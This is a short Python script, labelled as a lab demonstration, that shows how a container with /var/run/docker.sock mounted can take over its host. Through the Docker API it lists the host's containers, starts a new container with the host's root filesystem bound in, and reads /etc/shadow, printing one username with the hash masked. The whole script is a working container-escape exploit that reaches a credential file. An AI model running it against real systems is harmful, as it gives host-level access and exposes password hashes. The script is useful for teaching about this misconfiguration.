"""sock_demo.py: LAB ONLY. Run INSIDE a container that has /var/run/docker.sock mounted, to show what that grants:
list the host's containers, then start a new container with the host's root filesystem mounted and read a host file."""
import http.client, json, socket, time
class C(http.client.HTTPConnection):
    def connect(self): self.sock = socket.socket(socket.AF_UNIX); self.sock.connect("/var/run/docker.sock")
def call(m, p, body=None):
    c = C("docker"); c.request(m, p, json.dumps(body) if body else None, {"Content-Type": "application/json"}); r = c.getresponse(); return r.status, r.read()
st, b = call("GET", "/containers/json"); print("host containers:", [x["Names"][0] for x in json.loads(b)])
img = json.loads(call("GET", "/containers/json")[1])[0]["Image"]
st, b = call("POST", "/containers/create", {"Image": img, "Cmd": ["cat", "/host/etc/shadow"], "HostConfig": {"Binds": ["/:/host:ro"]}})
cid = json.loads(b)["Id"]; call("POST", f"/containers/{cid}/start"); time.sleep(2)
st, logs = call("GET", f"/containers/{cid}/logs?stdout=1")
lines = [l for l in logs.decode(errors="ignore").splitlines() if ":" in l]
print(f"new container with the host's / mounted read /etc/shadow: {len(lines)} lines, first: {lines[0][8:].split(':')[0]}:<hash hidden>")
call("DELETE", f"/containers/{cid}?force=1")
